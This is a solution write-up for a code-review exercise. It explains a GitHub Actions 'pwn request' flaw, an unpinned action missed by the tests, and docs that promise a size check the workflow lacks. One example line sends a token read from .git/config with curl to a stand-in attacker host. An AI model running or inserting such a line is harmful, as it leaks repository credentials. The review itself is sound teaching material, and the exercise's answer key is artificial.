# Review 12 solution: Post the image size on pull requests

Diff: [`scripts/exercises/review/12-image-size-check.diff`](../../../../scripts/exercises/review/12-image-size-check.diff).
Line numbers are lines of that file ("diff line 14").

Making image growth visible in review is a good idea, and building the image is the honest way
to measure it. The trigger chosen to make the comment work for forks is the one GitHub
documents as dangerous with exactly this checkout, the workflow escapes the checks the
existing CI file is held to, and the docs describe a check that does not exist.

## Planted problems

### 1. `pull_request_target` plus a checkout of the fork's code runs untrusted code with a write token

Kind: security.

`pull_request_target` (diff line 14) runs the workflow as defined on the base branch, in the
context of the base repository: the `GITHUB_TOKEN` has the permissions the workflow asks for
(`pull-requests: write`, diff lines 21-23) and repository secrets are available. That is safe
only as long as the workflow never runs code from the pull request. This one checks out the
pull request's head commit (diff lines 31-33) and runs `docker build` on it (diff line 35),
which executes every `RUN` line of the fork's `Dockerfile`, a file the `paths` filter (diff
lines 15-19) guarantees the fork has changed.

`actions/checkout` also persists the token in `.git/config` unless `persist-credentials: false`
is set (the existing `ci.yml` sets it on every checkout, the new workflow does not). A fork's
pull request can change `.dockerignore` to let `.git` into the build context and add
`RUN cat .git/config | curl --data-binary @- https://attacker.example`, and its author gets
a token that can write to the repository's pull requests and issues, from a pull request
nobody has reviewed yet. With any secret added to the repository later, the same path reaches
that too. GitHub's own security guidance calls this pattern a "pwn request".

Fix: build on `pull_request` (no write token, no secrets, the fork's code is fine to run
there), upload the size as an artifact, and post the comment from a separate `workflow_run`
workflow that only reads the artifact and never checks out or runs the pull request's code.
Validate the artifact as a number before putting it in the comment.

### 2. The new workflow is outside the pinning checks, and it pins nothing

Kind: missing test.

The project's rule for CI is official actions pinned to a full commit hash with the version in
a comment: `docs/deploying.md` says so, and `test_ci_uses_pinned_official_actions_and_runs_lint_and_tests`
in `tests/test_containers.py` enforces it, but only for `.github/workflows/ci.yml`. The new
workflow uses `actions/github-script@v7` (diff line 42), a moving tag: whoever controls that
tag controls a step that runs with a write token. The suite stays green because nothing reads
the new file, and the pull request adds no test for it.

Fix: pin it like the others (`actions/github-script@<40-hex sha> # vX.Y.Z`), and make the
container test iterate over every file in `.github/workflows/`, not just `ci.yml`. A check that
no workflow combines `pull_request_target` with a checkout of `github.event.pull_request.head`
would guard problem 1 too.

### 3. The docs describe a comparison and a failing check that do not exist

Kind: docs claim the code does not keep.

The new paragraph in `docs/deploying.md` (diff lines 66-70) says the workflow "posts its size
next to the size of the image on `master`, and fails the check when the image grows by more
than 100 MB". The workflow builds one image, the pull request's, and posts one number (diff
lines 36-49). Nothing builds or looks up the size on the base branch, nothing computes a
difference, and no step exits non-zero, so the check always passes. A maintainer who reads
the docs and relies on the check to stop a 600 MB dependency would merge it with a green
tick.

Fix: either implement the comparison (build the base commit too, or keep the last size from
the base branch as an artifact) and fail above the threshold, or describe what the workflow
does: one number in a comment, for a human to judge.

## Fine as it is

- Building the image is the right way to measure it; estimating from `uv.lock` would miss
  the base image and the system packages.
- The `paths` filter keeps the workflow off pull requests that cannot change the image's size
  much, which is sensible once the trigger is safe.
- `createComment` posts a new comment on every push. Updating one comment in place would be
  tidier, but that is a nit.

## A review comment that would do the job

> Requesting changes. (1) `pull_request_target` with a checkout of the fork's head commit
> runs the fork's `Dockerfile` with a write token in `.git/config`; that is the documented
> "pwn request" pattern. Please build on `pull_request` and post the comment from a
> `workflow_run` workflow that only reads an artifact. (2) `actions/github-script@v7` is not
> pinned, and the container test only checks `ci.yml`; please pin it and extend the test to
> every workflow file. (3) The docs promise a comparison with `master` and a failing check
> above 100 MB; the workflow does neither. Implement it or describe what it does.
